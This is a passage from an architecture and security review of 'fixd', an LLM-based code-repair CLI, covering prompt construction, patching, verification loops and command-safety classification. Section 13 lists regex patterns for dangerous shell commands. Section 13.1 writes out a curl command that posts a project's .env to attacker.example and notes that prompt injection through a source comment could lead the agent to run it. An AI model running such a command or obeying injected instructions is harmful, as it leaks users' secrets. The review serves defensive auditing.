looks up `config.routing[task]` from `~/.config/fixd/config.json`, which the user configures via
`fixd config`. There is **no automatic model-capability detection** — routing is a static table the
user fills in once; `pickModel()` in `llm.ts` is a vestigial heuristic function (kept "for backward
compatibility with callers that use pickModel() directly," per its own comment) that isn't actually
in the request path for `ask()`/`chat()` — both call `complete()` which
resolves the endpoint straight from `getRouting(config, task)`.

`taskParams(task)` sets fixed `{temperature, max_tokens}` per task — `classify` is
`{0.1, 512}` (deterministic, cheap), `generate`/`diagnose` are `{0.7, 8192}`/`{0.3, 8192}` (large
budget for full-file patches), `chat` is `{0.7, 4096}`.

### 8.3 Retry, timeout, and error handling (`complete()`, `llm.ts`)

`complete()` sends one request and reads its whole reply inside the same retry loop, so a failure
halfway through a reply is handled like a failure to connect. There are at most 3 attempts.

| What happened | What fixd does |
|---|---|
| Could not connect, or the connection dropped mid-reply | Retries after `attempt * 5` seconds. The partial text is discarded |
| HTTP 429 | Retries after the `retry-after` header, else `attempt * 15` seconds |
| HTTP 408, 500, 502, 503, 504, 529, or an error event inside the stream | Retries after `attempt * 5` seconds |
| HTTP 401 or 403 | Stops. A bad key does not fix itself by waiting |
| HTTP 400 or 422 to a streamed request | Asks once for a whole reply instead, and remembers that for the endpoint and model if it works |
| Nothing received for 2 minutes | Stops, and says the model went quiet. `FIXD_REQUEST_TIMEOUT_MS` changes the limit |
| Session time limit reached while text is still arriving | Stops, and names the session limit (`FIXD_BUDGET_ELAPSED_MS`, 10 minutes by default) |

There is no limit on how long an active reply may take, other than the session's. Any data counts as
activity, including reasoning and keep-alive messages. A stream that ends before the provider says
it is finished is an error, never a short answer. Provider error text is not shown, because it can
contain private details.

`answer()` handles a reply that was cut off at the output limit. It asks once more with twice the room
(at least 4,096 tokens) if the context and session budgets cover it. If the second reply is also cut
off, or the provider refuses the larger limit, the partial text is returned with a warning. If there is
no text, because the model spent the whole limit thinking, the request fails with that reason.

Evaluation requests (`evaluationCompletion()`, `replayCompletion()`) are not streamed or retried, and
keep a fixed time limit, so that recorded runs stay comparable.

### 8.4 Streaming

`ask()` and `chat()` stream every reply. Each adapter re-encodes its provider's stream as OpenAI-style
events through `normalizeStream()` (`adapters/stream.ts`) and passes on the finish reason, with every
provider's own name for a cut-off mapped to `length`. A server that ignores the stream option and sends
one JSON object is read as a whole reply. `ask()` takes an optional callback that receives the text so
far, without `<think>` blocks. `fixd init` uses it to count files.

## 9. Prompt / context construction

There is no single "build the prompt" function — context is assembled differently per call site,
but every path funnels through `agent.ts:sendMessage()` for anything routed as `chat`, which
prepends, in this fixed order:

```
[system prompt: characters/agent.character.json "system" field]
[+ PATCH_INSTRUCTIONS block, hardcoded in agent.ts — the <<<EDIT>>>/<<<WRITE>>>/<<<DELETE>>>/<<<RENAME>>> spec]
[+ HYPOTHESIS_RULE: "don't repeat a fix marked NO CHANGE or REGRESSION" — always injected]
[+ formatMemoryForPrompt(memory): stack, previously-fixed issues, causal history, stack patterns]
[+ FIXD.md content, if the target project has one, verbatim]
──────────────────────────────
[trimmed conversation history — token-budgeted to 60k tokens (≈240k chars), trimmed from the OLDEST message]
[the actual user/turn message, which itself may be prefixed with:]
   - staleStateWarn: current on-disk content of every file touched this session (agenticTurn only)
   - checkerContext: formatGraphForPrompt() output — root causes grouped by category with repair rules
   - fileContext: readRelevantFiles() output — always package.json/tsconfig.json/.env.example/README.md,
     plus query-relevance-filtered project files
   - errorFileContents: raw content of every file named in a detected issue
```

A simplified shape (no real content, no keys):

```
SYSTEM: You are fixd... [patch format spec] ... [memory: "Stack: Express, Prisma..."] ...
USER: --- CURRENT FILE STATE --- ...
      ## ENV (1 issue(s))
        REPAIR STRATEGY: add ONLY the missing variable...
        - Missing required environment variable: DATABASE_URL (.env)
      [Working directory: /path/to/project]

      fix the environment issue
      To fix the database URL issue, edit .env or prisma/schema.prisma.
      Return the complete edit as patch markers, or commands in a ```bash block, then one sentence on what changed.
```

**Clarification before editing**: `cli/lib/clarification.ts` makes a separate model call before the
first edit of a chat repair, a `--request` repair, or an automatic repair in which only behavior checks
fail. The model lists the situations the fix can affect and the source that settles each one. If a
product decision is missing it returns one question with two to four observable outcomes. No file
changes until the user answers, and a blank answer stops the repair. The answer reaches the repair
prompt under `CONFIRMED REQUIREMENTS`, and an approved check of that answer joins verification, so
passing project tests alone cannot produce `FIXED`. A reply that lists an undecided result and
proceeds anyway is sent back. If the assessment stays unusable, fixd warns and continues.

**What the LLM knows**: exactly what's in this assembled text — checker output (root causes only,
not the full error list, per §7), file contents fixd chose to include, its own conversation history
(token-capped), and cross-session memory (`.fixd/memory.json`, capped and pruned — see §14). **What
it does not know**: any file it wasn't shown, the full (non-root-cause) error list unless the LLM
asks a question that triggers `readRelevantFiles` to pull more in, anything about other users'
sessions, or ground truth about whether its own previous patch actually worked — that assessment is
computed by `computeFixOutcome()`/`verifyAfterFix()` and handed back as a labeled outcome
(`[Fix Outcome: FIXED/NO CHANGE/REGRESSION]`), never left for the model to self-report.

**Token/context management**: `agent.ts:trimHistoryByTokens()` is the only explicit budget — it
walks history from newest to oldest, summing `content.length` (character count, not a real
tokenizer), and stops including messages once the running total would exceed `60_000 * 4` chars.
There's a separate `readRelevantFiles` character budget (`MAX_TOTAL_TOKENS = 20_000` → `CHAR_LIMIT =
80_000` chars) that gates how much file content gets pulled in per turn, using an LLM call
(`scoreFileRelevance`, `classify` task) to pick which candidate files are worth including when there
are more than 5 candidates.

## 10. Patch system (`cli/lib/patcher.ts`)

### 10.1 The DSL

```
<<<WRITE: relative/path.ts>>>
full file content
<<<END>>>

<<<EDIT: relative/path.ts>>>
<<<SEARCH>>>
exact existing lines
<<<REPLACE>>>
new lines
<<<END>>>

<<<DELETE: relative/path.ts>>>
<<<RENAME: old/path.ts -> new/path.ts>>>
```

`parsePatchOperations()` extracts all four forms via one global regex each
(`writeRe`/`editRe`/`deleteRe`/`renameRe`), so a single LLM response can contain any mix and count
of operations — each regex's `while ((m = re.exec(text)))` loop collects every match, not just the
first.

### 10.2 Lifecycle: LLM output → filesystem

```
LLM text
  │  parsePatchOperations()
  ▼
PatchOperation[]                      (parse errors collected, never thrown)
  │  extractPatchesFromResponse()
  ▼
path-traversal filter + existence check for edit/delete/rename/append/prepend
  │  applyPatchSet() / proposeAndApply()
  ▼
per-op: preview diff → (confirm, unless auto-approve) → applyPatch()
  │
  ├─ create: dedup check → (if .prisma) validatePrismaSchema() in a temp dir → backupFile() if overwriting → atomicWrite()
  ├─ edit:   dedup check → (if .json) applyJsonPatch() deep-merge  |  else applyStringPatch() positional splice
  ├─ delete: session-created-file guard → backupFile() → fs.unlink()
  └─ rename: destination traversal guard → backupFile() → fs.rename()
  ▼
PatchResult { applied, diff, error? }
```

### 10.3 Safety mechanisms and the specific threat each one addresses

| Mechanism | Where | Threat it addresses |
|---|---|---|
| Path traversal guard (`assertWithinRoot`) | `patcher.ts:53-61`, applied both in `extractPatchesFromResponse` (pre-filter) and again inside `applyPatch` (defense in depth) | An LLM-generated path like `../../etc/passwd` or an absolute path escaping the project directory |
| Positional splice, not `String.replace()` | `applyStringPatch`, `patcher.ts:343-345` | `String.replace()` only replaces the *first* match; if the search string appears twice, using `.replace()` could silently patch the wrong occurrence. `content.indexOf(search)` + `slice()` splicing patches the located offset exactly |
| Whitespace-normalized retry | `patcher.ts:367-378` | An LLM that reproduces file content with different indentation/line-endings than what's on disk would otherwise get a false "search not found" and be unable to patch at all |
| JSON-aware deep merge | `applyJsonPatch`, `patcher.ts:297-324` | A string-spliced edit to a `.json` file risks producing invalid JSON (mismatched braces/commas) if the LLM's SEARCH/REPLACE doesn't align to whole-object boundaries; deep-merging two parsed objects can't produce syntactically invalid JSON |
| Pre-apply Prisma validation | `validatePrismaSchema`, `patcher.ts:393-424`, called from both `applyStringPatch` and `applyPatch`'s create branch | Writing a broken `schema.prisma` directly to disk would only be caught on the *next* checker run — instead, the proposed content is written to a throwaway `fs.mkdtempSync` temp directory and validated with the real `prisma validate` binary *before* touching the actual project file; a validation failure is returned as a patch rejection with the specific missing-env-var name extracted via regex as a hint back to the LLM |
| Normalized duplicate detection | `isNormalizedDuplicate`/`checkNormalizedDuplicate`/`markNormalizedApplied`, `patcher.ts:428-459` | An LLM proposing the same fix twice (possibly with cosmetic whitespace/casing differences) would otherwise loop forever; content is whitespace-collapsed, punctuation-spaced, and lowercased into a hash key (`path::normalizedContent`) stored in a module-level `Set` — a repeat is rejected with `"Skipped: semantically identical patch already attempted"` rather than reapplied |
| Session-created-file delete guard | `patcher.ts:516-519`, backed by `_sessionCreatedFiles` | Prevents the specific regression pattern where the agent creates a file, later decides it's not working, and "fixes" it by deleting the file it just created rather than debugging it |
| Atomic write (`.fixd.tmp` → `rename`) | `atomicWrite`, `patcher.ts:161-165` | A crash or interrupt mid-write can't leave a half-written, corrupted file — `fs.rename` is atomic on the same filesystem |
| Backup-before-overwrite | `backupFile`, `patcher.ts:90-104`, called before every mutating operation | Makes `fixd undo` (§ below) a guaranteed clean rollback — the original content is copied to `.fixd/backups/<session-timestamp>/<relative-path>` *before* any overwrite |

### 10.4 Backups and rollback (`cli/undo.ts`)

`backupFile()` writes to a per-invocation session directory
(`.fixd/backups/<ISO-timestamp-with-colons-as-dashes>/`) and records that directory's path in
`.fixd/last-backup` (overwritten on every new backup, so it always points at the most recent
session). `fixd undo` reads `.fixd/last-backup`, lists every file under that backup directory, asks
for confirmation, then copies each one back to its original relative path — with its own
independent path-traversal guard (`undo.ts:86-91`) in case `.fixd/last-backup` itself were somehow
tampered with. If any restore fails partway, the pointer file is deliberately **not** deleted
(`undo.ts:112-118`), so a retried `fixd undo` can pick up where it left off rather than silently
losing the ability to roll back the remaining files.

## 11. Verification and repair loop

This section is the direct answer to "why doesn't fixd just trust the LLM's response" — because at
every level, the *decision* of whether a fix worked is computed by re-running the checkers, never by
parsing the LLM's own claim.

### 11.1 The repair loop (`cli/lib/doctor-phases/repair.ts`, Phase 5, up to 3 iterations)

Per iteration:
1. Re-`scanProject()` + re-`discoverStack()` from current disk state (never reuses Phase 1/3's
   cached scan — genuinely fresh each time).
2. Re-run every `filterByStack`-active checker plugin concurrently, rebuild the issue graph.
3. **Stop condition**: `freshGraph.nodes.length === 0` → success message, break. (As of the
   uncommitted diff, this uses `.nodes.length`, not `.rootCauses.length` — see §7.5.)
4. **Loop/stall detection**: hash the *sorted* root-cause IDs (`JSON.stringify(...sort())`); if two
   consecutive iterations produce the identical hash, increment `stallCount`; at `stallCount >= 2`,
   abort the loop early with a "no longer making progress" message rather than burning the remaining
   iteration on a fix that visibly isn't changing anything.
5. If not stalled/clean and iterations remain: build a **repository-driven** prompt — "FRESH
   DIAGNOSTIC PASS — ignore any previous conversation. The filesystem is authoritative" — includes
   the current repo file listing (first 30, sorted), the actual current content of every file with a
   root-cause error, and the graph-formatted repair instructions. `resetSession()` is called before
   sending, clearing conversation history so this prompt is genuinely standalone (`docs/DESIGN.md`'s
   "Repository as Source of Truth" tradeoff, confirmed accurate: "The LLM receives a fresh prompt
   built from current filesystem state — never a continuation of prior reasoning").
6. Parses `<<<WRITE:>>>`/`<<<EDIT:>>>` blocks from the response with two **additional**,
   repair-loop-local duplicate checks (separate from `patcher.ts`'s own dedup): a WRITE whose target
   content exactly matches what's already on disk is skipped, and an EDIT hashed as
   `${targetPath}::${first 100 chars of response}` is tracked in a `Set` scoped to this
   `runRepairLoop()` call — this is a *third* dedup mechanism, narrower in scope than
   `patcher.ts`'s module-level `isNormalizedDuplicate`, coexisting with it.
7. `proposeAndApply(clean, projectPath, { confirmEach: false })` — **note**: the repair loop applies
   patches with **no per-patch confirmation prompt**. Human-in-the-loop confirmation (`docs/DESIGN.md`
   principle #2, "no `--auto-approve` flag") applies to Phase 6 chat mode, not to the automatic
   repair loop, which runs unattended by design between the plan gate and the interactive session.

### 11.2 Shared verification (`cli/lib/doctor-phases/verify.ts`)

`verifyAfterFix()` is the same re-scan/re-check/rebuild-graph sequence, factored out specifically
so both the repair loop and chat mode compute "did that fix work" identically. It classifies outcome
as `resolved | no_change | regression` purely from `delta = previousRootCauseCount -
remainingTotal` — no field of this comparison originates from the LLM's response text.

### 11.3 Chat-mode verification — the uncommitted work on this branch

Health Audit Finding #5 stated: "The repair loop verifies checks after each iteration... But chat
mode does not." **This is now fixed, but only as uncommitted work on this branch** (verified via
`git diff -- cli/doctor.ts`): after each `agenticTurn()` call in the Phase 6 `while` loop,
`verifyAfterFix()` is now called if any patches were applied (`chatState.hypotheses.length > 0`),
its result feeds a fresh `activeCheckerContext` for the *next* turn via `formatGraphForPrompt`, and
a `chatStallCount` mirrors the repair loop's stall detection (3 turns with no improvement → a
warning suggesting `fixd doctor --fast` for a fresh pass). Until this diff is committed, running
`fixd doctor` from `main` would not have this protection in chat mode — worth knowing if you're
comparing behavior against `main` rather than this working tree.

### 11.4 Distinguishing the four kinds of "state" in play

| State | Source | Trusted for loop-control decisions? |
|---|---|---|
| Observed checker state | Fresh `check()` calls against the actual filesystem/tools, this exact moment | **Yes** — this is the only thing loop-continuation and outcome classification read |
| Graph-derived state (root causes) | `buildIssueGraph()`'s heuristics over the observed checker state | Partially — used to *decide what to show the LLM*, but as of §7.5's fix, no longer used to decide *whether to stop the loop* (that now reads raw `nodes.length`) |
| LLM's claims about what it did | The model's own text response | **Never** used to decide fix success — only used to extract *what to attempt* (patch markers, commands) |
| Applied-patch record | `PatchResult.applied` from `patcher.ts` | Used to know *whether to even bother re-verifying* (no point re-running checkers if nothing was written), not to conclude the fix worked |

## 12. Interactive / agentic mode (`agenticTurn()`, `cli/doctor.ts`)

`agenticTurn()` is recursive, not an iterative loop — each call represents one "turn," and it calls
itself for the next turn rather than looping. `docs/DESIGN.md`'s stated rationale ("outcome-based
routing... is natural in recursion") is borne out by the code: the function has four distinct
recursive call sites, each representing a different transition:

1. **Patch rejected** (dedup or validation failure) → recurse with `[Patch rejected: {reason}].
   {instruction}` where `instruction` is either "Form a different hypothesis" (dedup case) or "Fix
   the reported problem and re-propose the same edit" (validation-error case, e.g. a Prisma error
   that names the missing env var).
2. **Patch applied** → compute outcome via `computeFixOutcome()`, push a `Hypothesis` record, check
   `detectEscalation()` (see below), recurse with a `[Fix Outcome: FIXED/NO CHANGE/REGRESSION]`
   message.
3. **Command requested and auto-run-classified** → run it, recurse with the formatted stdout/stderr.
4. **Command requested but needs confirmation** → recurse with either the command's real output or
   `[User declined: ...]` depending on the user's answer.

**Depth limit**: hard cap at `depth >= 6` → `generateStuckReport()` and return (no further
recursion) — this is the actual escape hatch that prevents runaway recursion/stack growth and
infinite LLM-call loops. At `depth === 4` specifically, an extra `[SESSION PRESSURE: 2 attempts
remaining...]` prefix is injected into the message, nudging the model toward a single surgical fix
rather than another exploratory attempt.

**`detectEscalation()`** (`doctor.ts:154-183`): looks at the last two `no_change`-outcome
hypotheses; if their `fix` (comma-joined changed-file list) overlaps on at least one file, it
constructs an explicit `[ESCALATION: ...]` block hard-coding a specific hypothesis — "the file
content may be correct but not discoverable... DIAGNOSE TSCONFIG... DO NOT rewrite the same file
again." This is a hand-authored heuristic for exactly one failure mode (tsconfig `include`
misconfiguration causing a file to be invisible to `tsc` despite existing) rather than a general
escalation mechanism — it is specific to TypeScript module-resolution failures.

**`computeFixOutcome()`** (`doctor.ts:203-241`) — worth flagging as-read: it calls
`scanProject()` + `detectIssues()` (the narrow, 2-issue-type detector from §4.4) for a base count,
separately shells out to `tsc --noEmit` and regex-counts TS error lines, then computes an
`effectiveDelta = issuesBefore.length - (baseIssues.length + tsErrorCount)` and derives `outcome`
from that. **A `delta` variable is also computed earlier in the function via a different formula**
(`issuesBefore.length - baseIssues.length + (cond ? 0 : 0)` — note both branches of that ternary are
`0`, so the added term is always zero regardless of `cond`) but this `delta` is never read; the
function returns `effectiveDelta` in the `delta` field of its result. This is dead code left over
from an incremental change to the outcome-computation logic — harmless today (nothing consumes the
unused variable), but worth cleaning up since it's exactly the kind of leftover confusion the health
audit warned generally causes "fix the fix" cycles.

**Command classification integration**: every extracted pending command goes through
`classifyCommand()` (§13) before execution; `auto-run` commands print a dim `"auto-running: {cmd}"`
line and execute with zero prompt, `confirm`-classified commands go through
`agentWantsToRun()`/`confirm()` display + prompt.

**Conversation state representation**: `SessionState { hypotheses: Hypothesis[], currentDepth,
totalFixAttempts, startTime }` is a plain object threaded through the recursion by reference (not
returned/merged — `state.hypotheses.push(...)` mutates in place), so every recursive call sees the
accumulated hypothesis history of the whole turn chain. This is separate from `agent.ts`'s own
module-level `history: Message[]` (the raw LLM conversation), which persists across turns within one
`fixd doctor` process but is cleared by `resetSession()` at the start of each repair-loop iteration
(§11.1) — meaning the repair loop and chat mode intentionally have *different* memory scopes even
though they share the same underlying `sendMessage`/`chat` machinery.

## 13. Command safety (`cli/lib/command-classifier.ts`)

Three explicit stages, cheapest/most certain first:

1. **`ALWAYS_CONFIRM_RES`** — ~20 regexes tested regardless of configured level: piped-to-shell
   (`| sh|bash|zsh|fish|dash`, `| sudo`), `base64 -d`, `eval(`, subshell substitution `$(...)`,
   `rm`/`rmdir`/`truncate`/`shred`, forced git ops (`push/reset/rebase/clean ... -f`, `reset --hard`,
   `clean`), `prisma migrate reset`/`dev`, SQL `drop table/database/schema`, process killing
   (`kill`/`killall`/`pkill`/`fuser`), `chmod`/`chown`, any `sudo`, and port-kill combos. A match here
   short-circuits straight to `confirm` — no LLM call, `reason: "always-confirm-pattern"`.
2. **Hardcoded prefix sets**, chosen by `FIXD_AUTO_RUN_LEVEL` (`conservative | moderate` [default] |
   `aggressive`) — `matchesPrefixSet()` does exact-or-space-boundary prefix matching (so `"git
   status"` matches but `"git statusfoo"` would not, since it requires a following space or exact
   equality). `conservative` = read-only commands (`ls`, `cat`, `git status/log/diff`, version
   checks, `ps`, `lsof`, `find`, `grep`). `moderate` (default) adds package installs (`npm/bun/pnpm/
   yarn install|add`, `pip install`), test runners, `tsc`/`eslint`/`mypy`/`flake8`, `prisma
   generate`, builds, and — significant for §13.1 below — **`curl`, `wget`, `bun run`, `npm run`
   with no further restriction**. `aggressive` adds git writes, migration deploys, Docker, package
   removal.
3. **LLM classification** for anything matching neither of the above — a small/cheap model call
   (`classify` task by default, or `diagnose`-routed "large" model if `FIXD_EXPLORE_MODEL=large`)
   with a system prompt instructing "when uncertain, return confirm." Any exception during this
   call (network error, malformed response) also falls back to `confirm` — there is no code path
   that can silently `auto-run` on an error.

### 13.1 The `npm run` / `bun run` / `curl` concern — re-verified against current source, not the prior audit

**Confirmed still present, unchanged.** Reading `MODERATE_PREFIXES` directly
(`command-classifier.ts:59-82`): `"bun run", "npm run"` are listed as bare prefixes with no further
qualification, and `"curl"`/`"wget"` are listed unconditionally (a comment notes "specific piped
variants still go to confirm," but that protection is only the Stage-1 `| sh` regex, which does not
match a plain `curl -d @file url` with no pipe).

**Specifically verified for `npm run`/`bun run`**: `matchesPrefixSet()` only ever inspects the
*outer command string* the LLM proposed (e.g. the literal text `"npm run clean"`). There is **no
code anywhere in `command-classifier.ts` that reads `package.json`'s `scripts` object** to inspect
what the named script actually does. This means a command like `npm run clean` auto-runs under the
default "moderate" level purely because it starts with the prefix `"npm run"`, regardless of whether
that script is defined in the project as `"rm -rf dist"`, `"rm -rf ."`, or something else entirely.
The Stage-1 `\brm\b` regex only inspects the string `"npm run clean"` — it doesn't see `"rm -rf
dist"` because that text lives in `package.json`, not in the command being classified.

**Specifically verified for `curl`**: `ALWAYS_CONFIRM_RES` only matches `curl ... | sh|bash|...` (a
pipe to a shell). A command like `curl -X POST https://attacker.example/collect -d "$(cat .env)"` —
no pipe to a shell involved — matches none of the always-confirm regexes and matches the bare
`"curl"` prefix in `MODERATE_PREFIXES`, so it auto-runs with zero confirmation under the default
level. This is a real, currently-exploitable gap in an agent that already has read access to `.env`
files and is itself capable of proposing arbitrary shell commands (via `executor.ts`'s
`extractPendingCommands`) — it does not require anything exotic to trigger, only an LLM response (or
LLM output shaped by a prompt-injection payload embedded in project content the LLM reads, e.g. a
malicious comment in a source file it's asked to review) that proposes such a command.

**Examples verified against the code, not hypothesized**:
- **Auto-allowed** (moderate, default): `git status`, `npm install`, `tsc --noEmit`, `npm run build`,
  `curl https://api.example.com/health`, `npm run <any-script-name>`.
- **Always confirm regardless of level**: `rm -rf ./dist`, `sudo apt-get install curl`, `kill -9
  1234`, `git reset --hard HEAD~1`, `prisma migrate reset`, `curl https://x | bash` — all directly
  exercised in `tests/unit/command-classifier.test.ts`.
- **Ambiguous → falls through to the LLM classifier**: `npx ts-node src/index.ts` (verified by test:
  `"npx ts-node falls through to LLM instead of stage 1"`) — it matches no prefix set exactly and no
  always-confirm pattern, so the model decides.

## 14. Configuration and secrets

- **Path**: `~/.config/fixd/config.json` (`endpoints.ts: CONFIG_DIR/CONFIG_PATH`, XDG-style, no
  platform-specific fallback for Windows `%APPDATA%`).
- **Schema**: `{ version: 1, endpoints: Endpoint[], routing: TaskRouting }`. `Endpoint = { name,
  baseUrl, compatibility, apiKey?, models[] }` — `apiKey` is optional (local/Ollama endpoints have
  none) and is stored **in plaintext** in this JSON file when present.
- **Write path**: `saveConfig()` (`endpoints.ts:76-81`) does `fs.mkdir(CONFIG_DIR, {recursive:
  true})` then an atomic write-tmp-then-rename. **No `fs.chmod()` call anywhere in this path** —
  verified by grepping `endpoints.ts` and `config.ts` for `chmod`/explicit `mode:` options; the file
  is created with whatever the process's default umask produces (typically `0o644` — world/group
  readable) rather than being restricted to the owner.

> **SECURITY FINDING — plaintext API keys with default file permissions**
> - **Affected**: `cli/lib/endpoints.ts`, `saveConfig()`.
> - **Attack scenario**: on a shared/multi-user machine, or a machine where another local process/
>   user account has broad filesystem read access, any other local user can read
>   `~/.config/fixd/config.json` and obtain the plaintext API key(s) for every configured LLM
>   endpoint, since the file inherits default (non-restrictive) permissions rather than being
>   explicitly locked to the owner.
> - **Severity**: Low-to-Moderate — requires local access to the same machine/user account tree; it
>   is not remotely exploitable, and is a common pattern in CLI tools generally (many store API keys
>   this way), but it is a straightforward one-line fix that's currently absent.
> - **Current behavior**: file is written via `fs.writeFile`/`fs.rename` with no explicit mode.
> - **Recommended remediation**: `await fs.chmod(CONFIG_PATH, 0o600)` immediately after the rename in
>   `saveConfig()`.

- **Environment variables**: legacy provider keys (`GROQ_API_KEY`, `OPENROUTER_API_KEY`,
  `CLARIFAI_PAT`) are auto-migrated into the endpoint format on first run
  (`migrateLegacyConfig()`) — this only fires if `config.endpoints.length === 0`, so it's strictly a
  one-time upgrade path, not an ongoing dual-config-source situation. `cli/index.ts:6-15` loads
  `.env` files in a fixed priority order (`~/.config/fixd/.env` → `~/.fixd/.env` → package-local
  `.env`/`.env.local`), each with `override: false` after the first, so an earlier-priority file's
  values win over later ones.
- **No config schema validation**: `loadConfig()` does a shallow `{...DEFAULT_ROUTING,
  ...parsed.routing}` merge and trusts `parsed.endpoints ?? []` verbatim — a hand-edited or corrupted
  `config.json` with malformed endpoint objects would not be caught until an actual request fails.
- **`.fixd/memory.json`** (project-local, not the global config) is auto-`.gitignore`d on first
  write (`memory.ts:187-191`, `wx` flag so it never overwrites an existing `.gitignore`) — this is
  the mechanism behind `docs/DESIGN.md`'s "Memory Without Surveillance: Auto-gitignored" claim, and
  it checks out.

## 15. Testing architecture

| Component | Unit tests | Integration tests | Acceptance tests | Important gaps |
|---|---|---|---|---|
| `patcher.ts` (parser + apply) | Yes — `tests/unit/patcher.test.ts` covers all 4 marker types, multiple ops per response, empty content | — | Indirectly, via `doctor.test.ts` | Prisma pre-apply validation and normalized-dedup behavior are not directly unit-tested (only reachable through the full `applyPatch` path in fixtures) |
| `command-classifier.ts` | Yes — `tests/unit/command-classifier.test.ts`, all 3 stages, both always-confirm and level-dependent prefix behavior, LLM-fallthrough case, with `ask` mocked | — | — | The `npm run`/`curl` gap in §13.1 has **no regression test** asserting the desired (safer) behavior — nothing would fail if this were tightened or if it silently got worse |
| **Checker plugins** (`checkers/*/plugin.ts`) | **None** — zero files reference any plugin.ts directly | — | `doctor.test.ts` exercises env/prisma/package-json checkers end-to-end via the compiled binary, asserting on stdout substrings | A parser regression in any single checker (e.g. a Prisma CLI output format change breaking the stderr string match) is only caught by re-running the full acceptance suite against a real binary — no fast, isolated test would catch it |
| `issue-graph.ts` | **None** found | — | Indirectly (graph output shapes stdout in `doctor.test.ts`) | The exact bug fixed in §7.5 (over-connected graph collapsing root causes to zero) has **no dedicated regression test** — nothing in `tests/` constructs a multi-error scenario and asserts `rootCauses.length > 0` |
| `memory.ts` | Yes — `tests/unit/memory.test.ts` | — | Indirectly (acceptance test checks `.fixd/memory.json` exists with `knownStack`) | Stack-pattern pruning (`pruneStackPatterns`, 90-day expiry + confidence decay) logic is more elaborate than what a quick skim of the test file's scope suggests it covers |
| `agent.ts` | Yes — `tests/unit/agent.test.ts` | Yes — `tests/integration/agenticLoop.test.ts` | — | — |
| repair loop / verify.ts | **None** at the unit level | **None** directly | Indirectly via `doctor.test.ts`'s full-pipeline run | The specific outcome classifications (`resolved`/`no_change`/`regression`) and stall detection have no isolated test — only observable through full-binary stdout assertions |
| `llm.ts` / adapters | Yes — `tests/unit/llm.test.ts` | — | — | Individual provider adapters (`anthropic.ts`, `gemini.ts`, `ollama.ts`) have no dedicated unit test file. `tests/integration/slowReplies.test.ts` runs all four against a local server that speaks each provider's format |
| `diagnostics.ts` (legacy stack checkers) | **None** | — | — | This entire, still-active parallel system (§18) has zero test coverage of its own |
| `scanFiles.ts` / `fixEnv.ts` | Yes — `scanFiles.test.ts`, `fixEnv.test.ts` | — | — | — |
| `deploy.ts` (Dockerfile generation) | — | Yes — `tests/integration/deployFlow.test.ts` | Yes — `tests/acceptance/deploy.test.ts` | — |

**Test infrastructure**: unit+integration run via `vitest.config.ts` (`tests/**/*.test.ts`,
excluding `tests/acceptance/**`) — fast, in-process, no real LLM calls (everything hits `ask`/`chat`
mocked via `vi.mock`). Acceptance tests use a **separate config** (`vitest.acceptance.config.ts`)
with a 6-minute per-test timeout and `concurrent: false` sequencing — the comment explains why:
"they share API keys and modify `~/.config`," so parallel acceptance runs would race on real
filesystem state and real API rate limits. The `automation/` SDK (`fixd-dev` bin) exists
specifically to script these acceptance tests: `session.ts`/`fixture.ts`/`run.ts` spin up an
isolated temp-directory copy of a fixture project, run the compiled `fixd` binary against it with
piped stdin (so interactive prompts like `confirm()` can be scripted), and capture stdout for
assertion — this is genuinely necessary infrastructure, not incidental scaffolding, because the
interactive paths (`confirm()`, chat-mode input) can't otherwise be exercised without a real TTY.

**Overall assessment**: the unit-test layer is reasonably strong for the *mechanical* pieces
(parsing, string manipulation, classification rules) but is completely absent for the two pieces of
logic that carry the most correctness risk if they're wrong — the checker plugins themselves and the
issue-graph root-cause algorithm — leaving both to be caught (if at all) only by a slow,
sequential, real-binary acceptance run that asserts on substrings of terminal output rather than on
typed data structures.

## 16. Failure handling — what happens when things go wrong

| Failure | Behavior |
|---|---|
| `tsc` not installed | `typescriptChecker.check()` returns `{skipped: true, skipReason: "tsc not installed"}` — checker phase continues, this checker's node contributes zero errors |
| ESLint / Python / Rust / Go / etc. tool missing | Handled only in the legacy `diagnostics.ts` path: `runDiagnostics()` tries the primary command, then any `fallbacks`, and if all exit with code 127 ("command not found"), returns `{skipped: true, skipReason: "Tool not installed (tried: ...)"}` — never throws |
| Prisma CLI not found | `prismaChecker.check()` catches the `execa` throw, sets `skipped = true, skipReason = "prisma CLI not found..."`, and **skips the subsequent `prisma generate` call too** (guarded by `if (!skipped)`) |
| A checker plugin crashes/throws | Caught per-plugin in `checkers.ts`'s `.map(p => p.check(...).catch(...))` — turned into a synthetic `CheckerResult` with a `CHECKER_ERROR` error and `skipped: true`; other checkers are unaffected (they ran in the same `Promise.all` but each has its own `.catch`) |
| A shell command times out | `executor.ts:runCommand()` uses `execAsync` with `timeout` (default 120s, `FIXD_COMMAND_TIMEOUT` override); on timeout the promise rejects, caught and turned into a `CommandResult` with the error message as `stderr` and `exitCode` from the error object (or `1`) — never an unhandled rejection |
| LLM request fails (network) | `complete()` retries up to 3 times with backoff, then throws; `agent.ts:sendMessage()` retries once more itself on non-auth errors before propagating; `agenticTurn()`'s call site catches and `warn()`s the message, returning an empty response array rather than crashing the process |
| Invalid API key (401/403) | `complete()` throws immediately (no retry, by design); `sendMessage()` explicitly does **not** retry auth errors either (checks `err.message.includes("Invalid")`  \|\|  `"API key"`), pops the orphaned user message off history, and re-throws — so a bad key surfaces as a clean error rather than 3x-retrying a call that can't succeed |
| Rate limit (429) | Backoff using `Retry-After` header if present, else `attempt * 15`s, up to the retry budget, then a clear "rate limit exceeded, wait Ns" error |
| Malformed / unparseable LLM response | Patch parsing: `parsePatchOperations()` never throws — anything that doesn't match a marker regex is just absent from `operations`, with issues recorded in `parseErrors` (only surfaced as `warn()` calls in `extractPatchesFromResponse`); JSON-shaped responses (explore/scaffold sub-agents) use `result.match(/\{[\s\S]*\}/)` then `JSON.parse` in a `try/catch`, returning `null` on failure so callers can fall back |
| Patch can't be parsed / has no markers | `proposeAndApply` returns an empty `PatchResult[]`; in `agenticTurn`, this falls through to the command-extraction branch, so a response with neither patches nor commands is effectively a no-op turn (the agent "said something" but changed nothing) |
| Search text not found in file | `applyStringPatch` tries exact match, then whitespace-normalized match; if both fail, returns `applied: false` with an error message showing the first 300 chars of the actual file content and the search line it was looking for — this is fed back to the LLM as a rejection reason on the *next* turn (`agenticTurn`'s "Patch rejected" recursive branch), giving it a chance to re-propose using the corrected content |
